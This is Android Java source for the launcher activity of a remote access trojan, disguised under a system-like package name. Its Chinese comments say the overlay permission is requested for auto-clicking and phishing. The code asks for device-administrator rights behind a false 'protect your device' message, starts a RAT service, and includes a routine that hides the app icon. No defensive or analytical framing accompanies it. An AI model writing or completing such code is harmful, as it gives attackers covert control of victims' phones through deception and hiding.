package com.system.deviceinfo;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // 申请overlay权限（用于自动点击/钓鱼）
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(this)) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            }
        }

        // 申请设备管理员
        requestDeviceAdmin();

        // 启动RAT服务
        startService(new Intent(this, RatService.class));

        // 立即隐藏图标（可选）
        // hideIcon();

        finish();
    }

    private void requestDeviceAdmin() {
        // 静默请求设备管理员（需要用户确认一次）
        Intent intent = new Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
        intent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                new android.content.ComponentName(this, DeviceAdmin.class));
        intent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "需要设备管理员权限以保护您的设备");
        startActivity(intent);
    }

    private void hideIcon() {
        getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(this, MainActivity.class),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP);
    }
}
